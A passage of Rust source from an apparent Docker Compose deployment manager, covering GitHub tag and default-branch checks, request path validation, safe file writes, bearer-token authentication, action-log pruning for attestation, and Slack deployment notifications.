    Ok(url)
}

/// Resolves `tag` (a tag, branch or commit) to its commit: 400 when it does not
/// exist, 502 when GitHub could not answer.
async fn get_tag_info(state: &AppState, tag: &str) -> Result<TagInfo, (StatusCode, String)> {
    const WHAT: &str = "the tag";
    // The whole tag is one path segment. Split at its slashes, a tag that ends
    // in `/status`, for example, would ask for something other than a commit.
    let url = repo_api_url(state, ["commits", tag]).map_err(|e| github_unavailable(WHAT, e))?;
    // GitHub answers 422 here for a ref that does not exist. A 404 means it
    // cannot show the repository at all.
    let commit: GitHubCommit = github_get(state, url, WHAT, reqwest::StatusCode::UNPROCESSABLE_ENTITY).await?
        .ok_or_else(|| (StatusCode::BAD_REQUEST, format!("tag not found: {}", tag)))?;
    ensure_commit_sha(&commit.sha).map_err(|e| github_unavailable(WHAT, e))?;
    Ok(commit.into())
}

/// Requires a commit to be at least `min_tag_age_hours` old. No commit is old
/// enough when that age is too large to compute.
fn ensure_min_age(state: &AppState, tag_info: &TagInfo) -> Result<(), (StatusCode, String)> {
    let newest_allowed = SignedDuration::try_from_hours(state.min_tag_age_hours)
        .and_then(|min_age| Timestamp::now().checked_sub(min_age).ok());
    if newest_allowed.is_none_or(|newest| tag_info.commit_date > newest) {
        return Err((
            StatusCode::BAD_REQUEST,
            format!("tag too recent: {} is less than {} hours old", tag_info.commit_date, state.min_tag_age_hours),
        ));
    }
    Ok(())
}

async fn validate_tag(state: &AppState, tag: &str) -> Result<TagInfo, (StatusCode, String)> {
    let tag_info = get_tag_info(state, tag).await?;
    ensure_min_age(state, &tag_info)?;
    Ok(tag_info)
}

#[derive(Deserialize)]
struct GitHubRepo {
    default_branch: String,
}

#[derive(Deserialize)]
struct GitHubComparison {
    status: String,
    behind_by: u64,
    base_commit: GitHubCommit,
    merge_base_commit: GitHubCommitRef,
}

#[derive(Deserialize)]
struct GitHubCommitRef {
    sha: String,
}

#[derive(Deserialize)]
struct GitHubRef {
    #[serde(rename = "ref")]
    name: String,
    object: GitHubCommitRef,
}

/// Maps a failed GitHub lookup to a 502 that names what could not be checked.
fn github_unavailable(what: &str, detail: impl std::fmt::Display) -> (StatusCode, String) {
    (StatusCode::BAD_GATEWAY, format!("could not check {}: {}", what, detail))
}

/// Reads one GitHub API resource as JSON. `None` when GitHub answers `missing`,
/// its status for something that does not exist; any other failure is a 502
/// that names what could not be checked.
async fn github_get<T: serde::de::DeserializeOwned>(
    state: &AppState,
    url: url::Url,
    what: &str,
    missing: reqwest::StatusCode,
) -> Result<Option<T>, (StatusCode, String)> {
    let resp = state.http.get(url)
        .header("User-Agent", "compose-manager")
        .send().await
        .map_err(|_| github_unavailable(what, "GitHub API request failed"))?;
    let status = resp.status();
    if status == missing {
        return Ok(None);
    }
    if !status.is_success() {
        return Err(github_unavailable(what, format!("GitHub API returned HTTP {}", status.as_u16())));
    }
    resp.json().await
        .map(Some)
        .map_err(|_| github_unavailable(what, "unexpected GitHub API response"))
}

/// The default branch of the configured repository, asked from GitHub on first
/// use. A failed lookup is not remembered, so the next request tries again.
async fn default_branch(state: &AppState) -> Result<&str, (StatusCode, String)> {
    const WHAT: &str = "the repository's default branch";
    state
        .default_branch
        .get_or_try_init(|| async {
            let url = repo_api_url(state, []).map_err(|e| github_unavailable(WHAT, e))?;
            let repo: GitHubRepo = github_get(state, url, WHAT, reqwest::StatusCode::NOT_FOUND).await?
                .ok_or_else(|| github_unavailable(WHAT, "GitHub API returned HTTP 404"))?;
            if !is_usable_branch_name(&repo.default_branch) {
                return Err(github_unavailable(WHAT, "unexpected branch name from GitHub"));
            }
            Ok(repo.default_branch)
        })
        .await
        .map(String::as_str)
}

/// Whether a branch name reported by GitHub can be placed in a request path:
/// `/`-separated components, none of them empty, `.` or `..`, and no control
/// characters. Any other character is fine, because each component is
/// percent-encoded as its own path segment.
fn is_usable_branch_name(name: &str) -> bool {
    !name.chars().any(char::is_control)
        && name.split('/').all(|c| !c.is_empty() && c != "." && c != "..")
}

/// The commit the default branch points at now, read by its exact ref. Any
/// answer other than that ref with a full commit SHA is a 502.
async fn default_branch_head(state: &AppState, branch: &str) -> Result<String, (StatusCode, String)> {
    const WHAT: &str = "the head of the default branch";
    let url = repo_api_url(state, ["git", "ref", "heads"].into_iter().chain(branch.split('/')))
        .map_err(|e| github_unavailable(WHAT, e))?;
    let head: GitHubRef = github_get(state, url, WHAT, reqwest::StatusCode::NOT_FOUND).await?
        .ok_or_else(|| github_unavailable(WHAT, format!("branch '{}' not found", branch)))?;
    if head.name.strip_prefix("refs/heads/") != Some(branch) {
        return Err(github_unavailable(WHAT, "unexpected ref from GitHub"));
    }
    ensure_commit_sha(&head.object.sha).map_err(|e| github_unavailable(WHAT, e))?;
    Ok(head.object.sha)
}

/// True when the comparison `<sha>...<branch head>` says `sha` is the branch
/// head or one of its ancestors: the head is not behind it and their merge base
/// is `sha` itself.
fn comparison_contains(cmp: &GitHubComparison, sha: &str) -> bool {
    matches!(cmp.status.as_str(), "ahead" | "identical")
        && cmp.behind_by == 0
        && cmp.merge_base_commit.sha == sha
}

/// Requires the commit `sha` (what `tag` resolved to) to be on the default
/// branch of the configured repository: the branch head or one of its
/// ancestors. Returns that commit as the comparison describes it. Anything
/// GitHub does not positively confirm is refused: 400 when the commit is not
/// on the branch, 502 when the check itself could not be completed or the
/// comparison is not about `sha`.
async fn ensure_on_default_branch(state: &AppState, tag: &str, sha: &str) -> Result<TagInfo, (StatusCode, String)> {
    const WHAT: &str = "the tag against the default branch";
    ensure_commit_sha(sha).map_err(|e| github_unavailable(WHAT, e))?;
    let branch = default_branch(state).await?;
    let head = default_branch_head(state, branch).await?;

    // Both sides of the comparison are commit SHAs. Asking for the second page
    // of one commit keeps the changed-file list out of the response.
    let basehead = format!("{}...{}", sha, head);
    let mut url = repo_api_url(state, ["compare", basehead.as_str()])
        .map_err(|e| github_unavailable(WHAT, e))?;
    url.query_pairs_mut().append_pair("per_page", "1").append_pair("page", "2");

    // No comparison (404) means GitHub finds no such commit or no common history.
    let cmp: Option<GitHubComparison> = github_get(state, url, WHAT, reqwest::StatusCode::NOT_FOUND).await?;
    if let Some(cmp) = cmp {
        if cmp.base_commit.sha != sha {
            return Err(github_unavailable(WHAT, "unexpected base commit from GitHub"));
        }
        if comparison_contains(&cmp, sha) {
            return Ok(cmp.base_commit.into());
        }
    }
    Err((
        StatusCode::BAD_REQUEST,
        format!("tag '{}' is not on the default branch: commit {} is not reachable from '{}'", tag, sha, branch),
    ))
}

/// Resolves the `tag` of a deploy request: everything `validate_tag` checks,
/// and the commit must be on the repository's default branch. A full commit
/// SHA already names its commit, so it needs no lookup: its date comes from the
/// comparison, which must be about exactly that commit.
async fn validate_deploy_tag(state: &AppState, tag: &str) -> Result<TagInfo, (StatusCode, String)> {
    let sha = if is_commit_sha(tag) {
        tag.to_owned()
    } else {
        validate_tag(state, tag).await?.commit_sha
    };
    let tag_info = ensure_on_default_branch(state, tag, &sha).await?;
    ensure_min_age(state, &tag_info)?;
    Ok(tag_info)
}

// --- Request path validation ---

const MAX_COMPOSE_FILE_LEN: usize = 255;
const MAX_TAG_LEN: usize = 200;

/// Entries that compose-manager and its launcher keep at the top of the work
/// directory, including earlier launcher versions (`compose-manager.yml`).
/// Compose files are placed in the same directory, so a request path may not
/// start with one of these names.
const RESERVED_WORK_DIR_NAMES: &[&str] = &[
    "actions.json",
    "deployed.json",
    ".env.launcher",
    "env-overrides",
    "compose-manager.yml",
    "launcher-state.json",
    "launcher-restart-request.json",
];

/// True when `name` is a reserved work directory entry, or one followed by a
/// dot suffix (`actions.json.tmp`, `launcher-state.json.lock`). ASCII case is
/// ignored.
fn is_reserved_work_dir_name(name: &str) -> bool {
    let name = name.as_bytes();
    RESERVED_WORK_DIR_NAMES.iter().any(|reserved| {
        let reserved = reserved.as_bytes();
        name.len() >= reserved.len()
            && name[..reserved.len()].eq_ignore_ascii_case(reserved)
            && (name.len() == reserved.len() || name[reserved.len()] == b'.')
    })
}

/// Validates the `file` field: a relative path of `/`-separated components made
/// only of `[A-Za-z0-9._-]`; no empty component, none starting with `.` (which
/// also excludes `.` and `..`), and a first component that is not reserved for
/// compose-manager's own files (see `RESERVED_WORK_DIR_NAMES`).
fn validate_compose_file(file: &str) -> Result<(), String> {
    if file.is_empty() || file.len() > MAX_COMPOSE_FILE_LEN {
        return Err("invalid file: must be 1-255 characters".into());
    }
    for comp in file.split('/') {
        if comp.is_empty()
            || !comp.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
        {
            return Err("invalid file: must be a relative path of [A-Za-z0-9._-] components".into());
        }
        if comp.starts_with('.') {
            return Err("invalid file: path components must not start with '.'".into());
        }
    }
    if file.split('/').next().is_some_and(is_reserved_work_dir_name) {
        return Err("invalid file: name is reserved for compose-manager's own files".into());
    }
    Ok(())
}

/// Validates the `tag` field: `[A-Za-z0-9._/-]`, no leading `/` or `-`, no
/// empty, `.` or `..` components, and no `..` anywhere.
fn validate_tag_name(tag: &str) -> Result<(), String> {
    let bad = || Err("invalid tag: must match [A-Za-z0-9._/-], no '..', no leading '/' or '-'".to_string());
    if tag.is_empty() || tag.len() > MAX_TAG_LEN || tag.starts_with('/') || tag.starts_with('-') || tag.contains("..") {
        return bad();
    }
    if !tag.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b'/')) {
        return bad();
    }
    if tag.split('/').any(|c| c.is_empty() || c == ".") {
        return bad();
    }
    Ok(())
}

/// Docker Compose service / container name: `[a-zA-Z0-9][a-zA-Z0-9_.-]*`,
/// at most 255 characters (so it can never be parsed as a CLI flag).
fn validate_service_name(name: &str) -> Result<(), String> {
    let mut bytes = name.bytes();
    let ok = !name.is_empty()
        && name.len() <= 255
        && bytes.next().is_some_and(|b| b.is_ascii_alphanumeric())
        && bytes.all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'));
    if ok {
        Ok(())
    } else {
        Err("invalid service name: must match [a-zA-Z0-9][a-zA-Z0-9_.-]* (max 255)".into())
    }
}

fn validate_service_names(names: &[String]) -> Result<(), (StatusCode, String)> {
    names
        .iter()
        .try_for_each(|n| validate_service_name(n))
        .map_err(|m| (StatusCode::BAD_REQUEST, m))
}

/// Single entry point for handlers that accept `file` and/or `tag`.
fn validate_request_paths(tag: Option<&str>, file: Option<&str>) -> Result<(), (StatusCode, String)> {
    if let Some(t) = tag {
        validate_tag_name(t).map_err(|m| (StatusCode::BAD_REQUEST, m))?;
    }
    if let Some(f) = file {
        validate_compose_file(f).map_err(|m| (StatusCode::BAD_REQUEST, m))?;
    }
    Ok(())
}

/// Builds the download URL under `base` from validated parts, pushing each
/// segment individually so nothing can be re-normalized into another path.
fn raw_file_url(base: &url::Url, owner: &str, repo: &str, reference: &str, file: &str) -> Result<url::Url> {
    validate_tag_name(reference).map_err(|m| anyhow!(m))?;
    validate_compose_file(file).map_err(|m| anyhow!(m))?;
    push_raw_segments(base, owner, repo, reference, file)
}

/// Segment-pushing URL builder, without input validation (tested directly).
fn push_raw_segments(base: &url::Url, owner: &str, repo: &str, reference: &str, file: &str) -> Result<url::Url> {
    let mut u = base.clone();
    {
        let mut seg = u.path_segments_mut().map_err(|_| anyhow!("cannot-be-a-base url"))?;
        seg.push(owner).push(repo);
        for c in reference.split('/') {
            seg.push(c);
        }
        for c in file.split('/') {
            seg.push(c);
        }
    }
    Ok(u)
}

/// Lexical join of a validated relative file under `work_dir`.
fn safe_target_path(work_dir: &Path, file: &str) -> Result<PathBuf, String> {
    validate_compose_file(file)?;
    let rel = Path::new(file);
    if !rel.components().all(|c| matches!(c, std::path::Component::Normal(_))) {
        return Err("invalid file path".into());
    }
    Ok(work_dir.join(rel))
}

/// Creates the parent directory of `target` without ever creating anything
/// outside `work_dir`: the deepest existing ancestor is resolved (following
/// symlinks) and checked first, then the remainder is created and re-checked.
async fn prepare_target_dir(work_dir: &Path, target: &Path) -> Result<(), String> {
    let parent = target.parent().ok_or("invalid file path")?;
    tokio::fs::create_dir_all(work_dir).await.map_err(|e| format!("Failed to create work dir: {}", e))?;
    let root = tokio::fs::canonicalize(work_dir).await.map_err(|e| format!("Failed to resolve work dir: {}", e))?;
    let outside = || "invalid file path: resolves outside work dir".to_string();

    let mut existing = parent;
    loop {
        match tokio::fs::symlink_metadata(existing).await {
            Ok(_) => break,
            Err(_) => existing = existing.parent().ok_or("invalid file path")?,
        }
    }
    let resolved = tokio::fs::canonicalize(existing).await.map_err(|e| format!("Failed to resolve file parent dir: {}", e))?;
    if !resolved.starts_with(&root) {
        return Err(outside());
    }
    tokio::fs::create_dir_all(parent).await.map_err(|e| format!("Failed to create file parent dir: {}", e))?;
    let resolved = tokio::fs::canonicalize(parent).await.map_err(|e| format!("Failed to resolve file parent dir: {}", e))?;
    if !resolved.starts_with(&root) {
        return Err(outside());
    }
    Ok(())
}

/// Writes `content` to `target` (under `work_dir`) via a temp file in the same
/// directory and an atomic rename, so a pre-existing symlink at the target is
/// replaced rather than followed.
async fn write_target_file(work_dir: &Path, target: &Path, content: &str) -> Result<(), String> {
    prepare_target_dir(work_dir, target).await?;
    if let Ok(md) = tokio::fs::symlink_metadata(target).await {
        if md.file_type().is_symlink() {
            return Err("invalid file path: target is a symlink".into());
        }
    }
    let parent = target.parent().ok_or("invalid file path")?;
    let name = target.file_name().ok_or("invalid file path")?.to_string_lossy().into_owned();
    let tmp = parent.join(format!(".{}.{:016x}.tmp", name, rand::random::<u64>()));
    let res = async {
        use tokio::io::AsyncWriteExt;
        let mut f = tokio::fs::OpenOptions::new().write(true).create_new(true).open(&tmp).await?;
        f.write_all(content.as_bytes()).await?;
        f.flush().await?;
        f.sync_all().await?;
        drop(f);
        tokio::fs::rename(&tmp, target).await
    }
    .await;
    if let Err(e) = res {
        let _ = tokio::fs::remove_file(&tmp).await;
        return Err(format!("Failed to write file: {}", e));
    }
    // Best-effort: persist the rename itself by fsyncing the parent directory.
    if let Ok(dir) = tokio::fs::File::open(parent).await {
        let _ = dir.sync_all().await;
    }
    Ok(())
}

/// Maps a GitHub raw-content status to a result: 400 when the file does not
/// exist at the tag, 502 for anything else but a 200. Other successes, such as
/// 204 or 206, do not carry the whole file.
fn check_fetch_status(status: reqwest::StatusCode, path: &str, tag: &str) -> Result<(), (StatusCode, String)> {
    if status == reqwest::StatusCode::NOT_FOUND {
        return Err((StatusCode::BAD_REQUEST, format!("file '{}' not found at tag '{}'", path, tag)));
    }
    if status != reqwest::StatusCode::OK {
        return Err((
            StatusCode::BAD_GATEWAY,
            format!("failed to fetch file '{}' at tag '{}': HTTP {}", path, tag, status.as_u16()),
        ));
    }
    Ok(())
}

/// True for a full commit SHA: exactly 40 lowercase hex characters.
fn is_commit_sha(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

/// A resolved commit SHA must be exactly 40 lowercase hex characters.
fn ensure_commit_sha(sha: &str) -> Result<()> {
    if is_commit_sha(sha) {
        Ok(())
    } else {
        Err(anyhow!("unexpected commit identifier from GitHub"))
    }
}

/// Fetches `path` at commit `sha`; `tag` is only used in user-facing messages.
/// 400 for a bad path or a file that does not exist, 502 when GitHub could not
/// serve the file.
async fn fetch_github_file(state: &AppState, tag: &str, sha: &str, path: &str) -> Result<String, (StatusCode, String)> {
    let url = ensure_commit_sha(sha)
        .and_then(|()| raw_file_url(&state.github_raw_base, &state.github_owner, &state.github_repo_name, sha, path))
        .map_err(|e| (StatusCode::BAD_REQUEST, e.to_string()))?;

    let resp = state.http.get(url)
        .send().await
        .map_err(|_| (StatusCode::BAD_GATEWAY, "Failed to fetch file from GitHub".to_string()))?;

    check_fetch_status(resp.status(), path, tag)?;

    resp.text().await
        .map_err(|_| (StatusCode::BAD_GATEWAY, "Failed to read file content".to_string()))
}

// --- Auth ---

/// Parses a comma-separated bearer token list (e.g. `BEARER_TOKEN=old,new`),
/// trimming whitespace and dropping empty entries so multiple tokens can be
/// active at once during a rotation (add the new token as a second entry,
/// move clients over, then remove the old one). Errors if no non-empty token
/// remains, so a missing or blank env var still fails startup as before.
fn parse_bearer_tokens(raw: &str) -> Result<Vec<String>> {
    let tokens: Vec<String> = raw
        .split(',')
        .map(|t| t.trim().to_string())
        .filter(|t| !t.is_empty())
        .collect();
    if tokens.is_empty() {
        return Err(anyhow!("must contain at least one non-empty token"));
    }
    Ok(tokens)
}

/// Constant-time token comparison to prevent timing attacks. Returns true if
/// `a` and `b` are equal, using a fixed-time algorithm that does not
/// short-circuit on the first mismatched byte.
fn token_eq(a: &str, b: &str) -> bool {
    a.as_bytes().ct_eq(b.as_bytes()).into()
}

/// Returns true if `token` constant-time-matches any of `expected`. Always
/// checks every configured token (no early exit), so the response time does
/// not leak which token position — if any — matched.
fn token_matches_any(token: &str, expected: &[String]) -> bool {
    expected.iter().fold(false, |matched, candidate| {
        matched | token_eq(token, candidate)
    })
}

fn verify_bearer_token(headers: &HeaderMap, expected: &[String]) -> Result<(), ApiResult> {
    let token = headers.get("Authorization")
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.strip_prefix("Bearer "))
        .ok_or_else(|| err(StatusCode::UNAUTHORIZED, "Missing or invalid Authorization header"))?;

    if !token_matches_any(token, expected) {
        return Err(err(StatusCode::UNAUTHORIZED, "Invalid token"));
    }

    Ok(())
}

fn verify_bearer_token_raw(headers: &HeaderMap, expected: &[String]) -> Result<(), (StatusCode, String)> {
    let token = headers.get("Authorization")
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.strip_prefix("Bearer "))
        .ok_or_else(|| (StatusCode::UNAUTHORIZED, "Missing or invalid Authorization header".to_string()))?;

    if !token_matches_any(token, expected) {
        return Err((StatusCode::UNAUTHORIZED, "Invalid token".to_string()));
    }

    Ok(())
}

// --- Action recording + actor attribution ---

/// HTTP header callers use to attribute an operation to a human or automation
/// (e.g. the dashboard sends "dashboard", ansible sends "ansible@gpu23"). When
/// absent we fall back to "automation". The value is sanitized (single line,
/// length-bounded) since it is echoed verbatim into Slack messages.
const ACTOR_HEADER: &str = "x-triggered-by";

fn extract_actor(headers: &HeaderMap) -> String {
    headers
        .get(ACTOR_HEADER)
        .and_then(|v| v.to_str().ok())
        .map(|s| {
            s.chars()
                .filter(|c| *c != '\n' && *c != '\r')
                .take(80)
                .collect::<String>()
                .trim()
                .to_string()
        })
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "automation".to_string())
}

/// Days of deployment history kept in the action log.
const ACTION_LOG_RETENTION_DAYS: i64 = 7;

/// Drop actions that are no longer needed; returns how many were removed.
/// Kept: entries inside the retention window (or with unparseable timestamps),
/// the last `compose_manager_started` entry so the running image stays
/// attested, and, for each deployed record with a file, the `compose_up` that
/// deployed it plus later `compose_up`/`compose_down` entries for that file
/// (they can change what is running). Order of kept entries is preserved.
///
/// The caller chooses which deployed records to pass. `record_action` passes
/// only records of projects that have live containers (see
/// `select_anchor_records`); the report passes all of them.
fn prune_actions(
    actions: &mut Vec<DeploymentAction>,
    now: Timestamp,
    deployed: &[DeployedRecord],
) -> usize {
    let cutoff = now - SignedDuration::from_hours(24 * ACTION_LOG_RETENTION_DAYS);
    let last_started = actions
        .iter()
        .rposition(|a| a.action == "compose_manager_started");

    // (file, anchor index) for each deployed record that has an anchor.
    let mut anchors: Vec<(&str, usize)> = Vec::new();
    for d in deployed {
        let Some(f) = d.file.as_deref() else { continue };
        let is_up = |a: &DeploymentAction| a.action == "compose_up" && a.file.as_deref() == Some(f);
        let exact = actions.iter().rposition(|a| {
            is_up(a)
                && d.commit.as_ref().is_none_or(|c| a.commit.as_ref() == Some(c))
                && d.file_sha256.as_ref().is_none_or(|h| a.file_sha256.as_ref() == Some(h))
        });
        if let Some(i) = exact.or_else(|| actions.iter().rposition(is_up)) {
            anchors.push((f, i));
        }
    }

    let before = actions.len();
    let mut idx = 0usize;
    actions.retain(|a| {
        let i = idx;
        idx += 1;
        if Some(i) == last_started {
            return true;
        }
        if parse_record_timestamp(&a.timestamp).is_none_or(|t| t >= cutoff) {
            return true;
        }
        anchors.iter().any(|(f, anchor)| {
            i == *anchor
                || (i > *anchor
                    && (a.action == "compose_up" || a.action == "compose_down")
                    && a.file.as_deref() == Some(*f))
        })
    });
    before - actions.len()
}

/// Current deployed record of every project (cloned, lock released).
fn deployed_snapshot(state: &AppState) -> Vec<DeployedRecord> {
    state
        .deployed_projects
        .read()
        .expect("deployed_projects lock poisoned")
        .values()
        .map(|p| p.current.clone())
        .collect()
}

/// Current deployed record of every project, keyed by project name.
fn deployed_snapshot_by_project(state: &AppState) -> BTreeMap<String, DeployedRecord> {
    state
        .deployed_projects
        .read()
        .expect("deployed_projects lock poisoned")
        .iter()
        .map(|(k, p)| (k.clone(), p.current.clone()))
        .collect()
}

/// Parse `docker ps -a --format '{{.Label "com.docker.compose.project"}}\t{{.State}}'`
/// output into the set of Compose projects with at least one container that is
/// running, restarting or paused. Lines with an empty project label are ignored.
fn parse_live_projects(out: &str) -> BTreeSet<String> {
    out.lines()
        .filter_map(|line| {
            let (project, state) = line.split_once('\t')?;
            let project = project.trim();
            let state = state.trim();
            (!project.is_empty() && matches!(state, "running" | "restarting" | "paused"))
                .then(|| project.to_string())
        })
        .collect()
}

/// Compose projects that currently have a live container, or `None` when the
/// docker command fails or times out.
async fn live_compose_projects() -> Option<BTreeSet<String>> {
    let out = docker_stdout(&[
        "ps",
        "-a",
        "--format",
        "{{.Label \"com.docker.compose.project\"}}\t{{.State}}",
    ])
    .await?;
    Some(parse_live_projects(&out))
}

/// Pick the deployed records that may anchor old log entries. Only projects
/// with live containers anchor. All records are used when the live set is
/// unknown (docker failed) or contains none of the deployed projects (the
/// containers may not be up yet).
fn select_anchor_records(
    deployed: &BTreeMap<String, DeployedRecord>,
    live: Option<&BTreeSet<String>>,
) -> Vec<DeployedRecord> {
    match live {
        Some(live) if deployed.keys().any(|k| live.contains(k)) => deployed
            .iter()
            .filter(|(k, _)| live.contains(*k))
            .map(|(_, r)| r.clone())
            .collect(),
        _ => deployed.values().cloned().collect(),
    }
}

/// The action list as served in the attestation report: a pruned copy of the
/// stored log. Pure; takes no lock and never writes.
fn report_actions(
    actions: &[DeploymentAction],
    now: Timestamp,
    deployed: &[DeployedRecord],
) -> Vec<DeploymentAction> {
    let mut v = actions.to_vec();
    prune_actions(&mut v, now, deployed);
    v
}

/// Returns `(actions_hash_hex, report_data)`: report_data is 64 bytes,
/// `sha256(canonicalize_actions(actions))` followed by the nonce.
fn attestation_binding(actions: &[DeploymentAction], nonce: &[u8; 32]) -> (String, Vec<u8>) {
    let actions_hash: [u8; 32] = sha2::Sha256::digest(canonicalize_actions(actions).as_bytes()).into();
    let mut report_data = vec![0u8; 64];
    report_data[..32].copy_from_slice(&actions_hash);
    report_data[32..64].copy_from_slice(nonce);
    (hex::encode(actions_hash), report_data)
}

/// Append a deployment action to the in-memory log and persist it to disk.
/// Returns `Err(())` if the disk write failed (the error is already logged);
/// callers map this to a 500. Slack notification is fired separately by the
/// caller, since streaming ops (compose up/down) only learn their outcome when
/// the NDJSON stream terminates.
///
/// When pruning, anchors only come from projects with live containers. If
/// docker cannot be queried, or none of the deployed projects is live, all
/// deployed records anchor. Docker is queried before the actions lock is taken.
async fn record_action(state: &Arc<AppState>, action: &DeploymentAction) -> Result<(), ()> {
    let by_project = deployed_snapshot_by_project(state);
    let live = live_compose_projects().await;
    let deployed = select_anchor_records(&by_project, live.as_ref());
    debug!(
        live_filter_known = live.is_some(),
        deployed = by_project.len(),
        anchored = deployed.len(),
        "Selected action log anchors"
    );
    let mut actions = state.actions.write().await;
    actions.push(action.clone());
    let removed = prune_actions(&mut actions, Timestamp::now(), &deployed);
    if removed > 0 {
        info!(removed, kept = actions.len(), "Pruned action log");
    }
    if let Err(e) = persist_actions_to_disk(&state.work_dir, &actions).await {
        error!(error_kind = ?e.kind(), "Failed to persist action log to disk");
        return Err(());
    }
    Ok(())
}

/// Best-effort Slack notifications for CVM operations (nearai/infra#141).
///
/// Notifications never block or fail a handler: when no webhook is configured
/// the call is a no-op, and delivery happens on a detached task whose errors
/// are logged and swallowed.
mod notify {
    use super::{AppState, DeploymentAction};
    use std::sync::Arc;
    use tracing::warn;

    /// Carried on an `NdjsonStream` so a streaming compose op can notify Slack
    /// with its real exit status once the stream terminates.
    pub struct CompletionNotice {
        pub state: Arc<AppState>,
        pub action: DeploymentAction,
        pub actor: String,
        /// Resolved Compose project this op ran under, so the success hook can
        /// rotate the right per-project deployed record. Threaded HERE (not on
        /// DeploymentAction) so the attested action schema — and thus
        /// `report_data = SHA256(canonical actions)` — is unchanged.
        pub project: String,
    }

    /// Render a `DeploymentAction` into a Slack message. `outcome` is
    /// `Some(true/false)` when the result is known (succeeded/failed) or `None`
    /// when not applicable.
    pub fn format_message(
        action: &DeploymentAction,
        instance_label: &str,
        actor: &str,
        outcome: Option<bool>,
    ) -> String {
        let host = if instance_label.is_empty() {
            "unknown-host"
        } else {
            instance_label
        };
        let failed = matches!(outcome, Some(false));
        let emoji = if failed {
            ":x:"
        } else {
            match action.action.as_str() {
                "compose_up" => ":rocket:",
                "compose_stage" => ":package:",
                "compose_down" => ":octagonal_sign:",
                "docker_restart" => ":arrows_counterclockwise:",
                "docker_clean" => ":broom:",
                a if a.starts_with("dstack_agent_") => ":satellite_antenna:",
                a if a.starts_with("kernel_algif") => ":lock:",
                _ => ":information_source:",
            }
        };
        let detail = match action.action.as_str() {
            "compose_up" => {
                let title = if failed { "Deploy failed" } else { "Deployed" };
                let mut d = format!("*{}* on `{}`", title, host);
                if let Some(f) = &action.file {
                    d.push_str(&format!(" — `{}`", f));
                }
                if let Some(t) = &action.tag {
                    d.push_str(&format!(" → `{}`", t));
                }
                if !action.services.is_empty() {
                    d.push_str(&format!(" ({})", action.services.join(", ")));
                }
                d
            }
            "compose_stage" => {
                let title = if failed { "Stage failed" } else { "Staged (not activated)" };
                let mut d = format!("*{}* on `{}`", title, host);
                if let Some(f) = &action.file {
                    d.push_str(&format!(" — `{}`", f));
                }
                if let Some(t) = &action.tag {
                    d.push_str(&format!(" → `{}`", t));
                }
                if !action.services.is_empty() {
                    d.push_str(&format!(" ({})", action.services.join(", ")));
                }
                d
            }
            "compose_down" => {
                let title = if failed { "Stop failed" } else { "Stopped" };
                let mut d = format!("*{}* on `{}`", title, host);
                if let Some(f) = &action.file {
                    d.push_str(&format!(" — `{}`", f));
                }
                if let Some(t) = &action.tag {
                    d.push_str(&format!(" (`{}`)", t));
                }
                if !action.services.is_empty() {
                    d.push_str(&format!(" [{}]", action.services.join(", ")));
                }
                d
            }
            "docker_restart" => {
                let c = action.container.as_deref().unwrap_or("?");
                if failed {
                    format!("*Restart of container* `{}` *failed* on `{}`", c, host)
                } else {
                    format!("*Restarted container* `{}` on `{}`", c, host)
                }
            }
            "docker_clean" => {
                let title = if failed {
                    "Docker prune failed"
                } else {
                    "Docker prune complete"
                };
                format!("*{}* on `{}`", title, host)
            }
            a if a.starts_with("dstack_agent_") => {
                let verb = a.strip_prefix("dstack_agent_").unwrap_or(a);
                if failed {
                    format!("*dstack-agent {} failed* on `{}`", verb, host)
                } else {
                    let past = match verb {
                        "start" => "started",
                        "stop" => "stopped",
                        "restart" => "restarted",
                        other => other,
                    };
                    format!("*dstack-agent {}* on `{}`", past, host)
                }
            }
            a if a.starts_with("kernel_algif") => {
                if failed {
                    format!("*Kernel algif blacklist failed* (`{}`) on `{}`", a, host)
                } else {
                    format!("*Kernel algif blacklist applied* on `{}`", host)
                }
            }
            other => {
                let suffix = if failed { " failed" } else { "" };
                format!("*{}{}* on `{}`", other, suffix, host)
            }
        };
        format!("{} {} · by {}", emoji, detail, actor)
    }

    /// Fire a Slack notification for `action` on a detached task. No-op when no
    /// webhook is configured.
    pub fn spawn_action(
        state: &Arc<AppState>,
        action: &DeploymentAction,
        actor: &str,
        outcome: Option<bool>,
    ) {
        let webhook = match &state.slack_webhook_url {
            Some(w) => w.clone(),
            None => return,
        };
        let text = format_message(action, &state.instance_label, actor, outcome);
        let http = state.http.clone();
        tokio::spawn(async move {
            send(&http, &webhook, &text).await;
        });
    }

    async fn send(http: &reqwest::Client, webhook: &str, text: &str) {
        let body = serde_json::json!({ "text": text });
        match http.post(webhook).json(&body).send().await {
            Ok(resp) if resp.status().is_success() => {}
            Ok(resp) => warn!(status = %resp.status(), "Slack notification returned non-success status"),
            Err(e) => {
                let error_kind = if e.is_timeout() {
                    "timeout"
                } else if e.is_connect() {
                    "connect"
                } else if e.is_builder() {
                    "build"
                } else {
                    "request"
                };
                warn!(error_kind, "Failed to send Slack notification");
            }
        }
    }
}

// --- NDJSON Streaming ---

/// Parameters needed to rebuild the `compose up` command for a single retry.
struct EndpointRetry {
    work_dir: PathBuf,
    /// Resolved Compose project name (same one the original `up` used), so the
    /// retry runs under the identical project rather than re-deriving it.
    project: String,
    up_args: Vec<String>,
    file: String,
    env_files: Vec<String>,
    services: Vec<String>,
    /// Path to the per-request temp env file (the same file the original `up`
    /// used), so the retry carries identical env vars. The stream owns cleanup;
    /// this is a read-only reference to the same path.
    temp_env_file: Option<PathBuf>,
}

impl EndpointRetry {
    fn build_cmd(&self) -> AsyncCommand {
        let args_ref: Vec<&str> = self.up_args.iter().map(|s| s.as_str()).collect();
        // A retry is always a REAL apply (the endpoint-conflict recovery only
        // fires on a non-dry-run up), so dry_run=false.
        build_compose_cmd(&self.work_dir, &self.project, &args_ref, &self.file, &self.env_files, &self.services, self.temp_env_file.as_deref(), false)
    }
}

/// Parse distinct `(network, container)` pairs from buffered stderr lines.
/// A line counts only when it is Docker's whole error, "Error response from
/// daemon: endpoint with name X already exists in network Y" (newer engines
